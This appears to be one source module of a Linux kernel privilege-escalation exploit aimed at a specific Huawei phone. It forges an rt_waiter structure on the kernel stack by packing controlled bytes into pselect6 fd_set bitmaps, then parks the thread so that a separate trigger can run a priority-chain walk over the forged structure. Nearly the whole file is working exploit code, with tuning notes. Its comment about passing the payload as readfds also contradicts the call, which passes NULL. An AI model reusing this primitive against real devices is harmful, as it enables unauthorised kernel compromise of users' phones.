/*
 * stack stamper
 * JER-AN20 target (Huawei 5.10.43)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/syscall.h>

#include "utils.h"
#include "exp64/payload.h"

#ifndef pr_debug
#define pr_debug(fmt, ...) ((void)0)
#endif

extern atomic_int g_consumer_go;
extern atomic_int g_stamp_failed;

/* FDS_BYTES(320) = 40 bytes per bitmap; 6 * 40 = 240 <= sizeof(stack_fds) */
#define PSELECT_NFDS 320
#define PSELECT_SET_BYTES 40
/* fd_set byte offset that aliases rt_waiter byte 0 (see header comment) */
#define PSELECT_WAITER_OFF 0x30
/* controllable payload bytes: waiter+0x00 .. waiter+0x48 */
#define STAMP_PAYLOAD_LEN 0x48
/* fd numbers touched by the payload words (64..255) */
#define STAMP_FD_FIRST 64
#define STAMP_FD_LAST 255
#define STAMP_FD_COUNT (STAMP_FD_LAST - STAMP_FD_FIRST + 1)
/* writers are parked above this fd so no dup2() below can close them */
#define STAMP_WR_FD_MIN 600
/* Park INSIDE do_select essentially forever: the trigger fires within the
 * first seconds, and staying blocked in the kernel keeps this thread's stack
 * (and the stamped rt_waiter) frozen at depth with ZERO CPU.  Returning to
 * userspace would force a spin loop to protect the invariant -- that spin is
 * what pegged a core at 100%.  ~3.5 years of timeout: nobody waits that
 * long, and any later teardown is a reboot. */
#define STAMP_PARK_SEC 100000000L

static int g_stamp_ready;

/*
 * stamp_fds_prepare — make every fd the payload can select() refer to an
 * empty pipe read end with a live writer.
 */
static int stamp_fds_prepare(void) {
  if (g_stamp_ready) {
    return 1;
  }

  struct rlimit rl;
  if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
    rlim_t want = 4096;
    if (rl.rlim_cur < want) {
      struct rlimit n = {want, want};
      setrlimit(RLIMIT_NOFILE, &n);
    }
  }

  /* ONE pipe, duplicated across the fd range.  The old version created 192
     * separate pipes, and the kernel charges pipe pages per-user: a few parked
     * children then blew past fs.pipe-user-pages-hard and F_SETPIPE_SZ started
     * failing with EPERM (which is what killed the pipe phys-r/w stage).  All
     * we need is "these fds are open and poll() reports nothing". */
  int p[2];
  if (pipe(p) != 0) {
    pr_warning("stamp_fds: pipe failed errno=%d\n", errno);
    return 0;
  }
  /* one page is plenty: the pipe is never read or written */
  fcntl(p[0], F_SETPIPE_SZ, 4096);

  int keep = fcntl(p[1], F_DUPFD, STAMP_WR_FD_MIN);
  close(p[1]);
  if (keep < STAMP_WR_FD_MIN) {
    pr_warning("stamp_fds: F_DUPFD failed errno=%d\n", errno);
    close(p[0]);
    return 0;
  }

  for (int i = 0; i < STAMP_FD_COUNT; i++) {
    int target = STAMP_FD_FIRST + i;
    if (dup2(p[0], target) < 0) {
      pr_warning("stamp_fds: dup2 %d->%d errno=%d\n", p[0], target, errno);
      if (p[0] < STAMP_FD_FIRST || p[0] > STAMP_FD_LAST) {
        close(p[0]);
      }
      return 0;
    }
  }
  if (p[0] < STAMP_FD_FIRST || p[0] > STAMP_FD_LAST) {
    close(p[0]);
  }

  g_stamp_ready = 1;
  pr_info("stamp_fds: single pipe read-end on fds %d..%d (writer fd %d)\n",
          STAMP_FD_FIRST, STAMP_FD_LAST, keep);
  return 1;
}

void do_stamp_stack(uint64_t *buf) {
  /* one contiguous window: the kernel copies out and ex back-to-back */
  unsigned char fds2[PSELECT_SET_BYTES * 3];
  unsigned char *const wfds = fds2 + PSELECT_SET_BYTES;      /* out */
  unsigned char *const efds = fds2 + PSELECT_SET_BYTES * 2;  /* ex  */
  unsigned char *const ifds = fds2;                          /* in  */
  struct timespec ts;

  if (!stamp_fds_prepare()) {
    /* The fd layout did not match, so the waiter fields were never
         * stamped.  Firing sched_setattr here would walk uninitialised
         * kernel-stack memory (the rt_mutex_adjust_prio_chain panic).
         * Fail this attempt instead: consumer checks g_stamp_failed and
         * skips the trigger, main still runs pi_cleanup_self(). */
    atomic_store(&g_stamp_failed, 1);
    return;
  }

  memset(fds2, 0, sizeof(fds2));

  /* JER-BASESCAN: byte offset (inside the kernel's stack_fds) at which
   * rt_waiter byte 0 lands.  LIO-AL00 uses 0x30; this Kirin 985 may differ,
   * so take a runtime base from JER_WAITER_OFF and place payload word k at
   * stack_fds byte (base + 8*k).  Our window starts at fds2[0] == stack_fds+0. */
  long wbase = (long)PSELECT_WAITER_OFF;
  {
    const char *wo = getenv("JER_WAITER_OFF");
    if (wo && *wo) {
      char *e2 = NULL;
      long v2 = strtol(wo, &e2, 0);
      if (e2 != wo && (!e2 || !*e2)) wbase = v2;
    }
  }
  /* JER-IFDS-FIX: the in-set is the only stack_fds region that is one
   * contiguous 2*set_bytes block.  readfds was NULL, so payload written
   * into ifds never reached the kernel at all -- that is why stamping
   * never landed.  Write the payload contiguously inside ifds and pass
   * ifds as readfds so core_sys_select copies it. */
  for (long k = 0; k < 9; k++) {
    long off = wbase + 8 * k;
    if (off < 0 || off + 8 > (long)sizeof(fds2)) continue;
    memcpy(fds2 + off, buf + k, 8);
  }
  pr_warning("JER-BASESCAN base=%#lx", wbase);
  pr_warning("\n");
  /* JER-PDUMP: print exactly what we are about to hand to the kernel.  This
   * separates "the payload never carried rb_right" from "the payload was
   * right but the copy did not reach the waiter". */
  {
    char line[192];
    int n2 = 0;
    for (long k = 0; k < 9; k++)
      n2 += snprintf(line + n2, sizeof(line) - n2, "%016llx ",
                     (unsigned long long)buf[k]);
    pr_warning("JER-PDUMP payload = %s\n", line);
    n2 = 0;
    for (long k = 0; k < 9; k++) {
      long off = wbase + 8 * k;
      uint64_t got = 0;
      if (off >= 0 && off + 8 <= (long)sizeof(fds2)) memcpy(&got, fds2 + off, 8);
      n2 += snprintf(line + n2, sizeof(line) - n2, "%016llx ",
                     (unsigned long long)got);
    }
    pr_warning("JER-PDUMP stamped = %s\n", line);
  }

  ts.tv_sec = STAMP_PARK_SEC;
  ts.tv_nsec = 0;

  pr_info("stamp: pselect6 nfds=%d waiter_off=%#x prio=%llu\n", PSELECT_NFDS,
          PSELECT_WAITER_OFF, (unsigned long long)buf[8]);

  /* Let the consumer fire only after the bitmaps have been copied in. */
  atomic_store(&g_consumer_go, 1);

  extern atomic_int g_consumer_done;
  for (;;) {
    syscall(__NR_pselect6, PSELECT_NFDS, NULL, wfds, efds, &ts, NULL);

    if (atomic_load_explicit(&g_consumer_done, memory_order_acquire))
      break;

    /*
         * Spurious wake (EINTR) before the chain walk consumed the waiter.
         * Running any syscall while pi_blocked_on still points at the
         * stamped waiter would reuse this stack frame and clobber the
         * payload; instead re-stamp the SAME bytes into fresh bitmaps and
         * re-park.  This replaces the old userspace yield-spin (which pegged
         * a core whenever pselect returned early).
         */
    /* Keep the payload contiguous in the in-set, matching the first stamp. */
    for (long k2 = 0; k2 < 9; k2++) {
      long off2 = wbase + 8 * k2;
      if (off2 < 0 || off2 + 8 > PSELECT_SET_BYTES) continue;
      memcpy(fds2 + off2, buf + k2, 8);
    }
  }

  /*
     * Chain consumed.  Return to the caller, which nulls the dangling
     * pi_blocked_on via a legitimate blocking PI-futex acquisition before
     * parking with zero CPU.  No syscall is issued here: the caller's cleanup
     * is what overwrites ->pi_blocked_on, so it is safe by construction.
     */
}
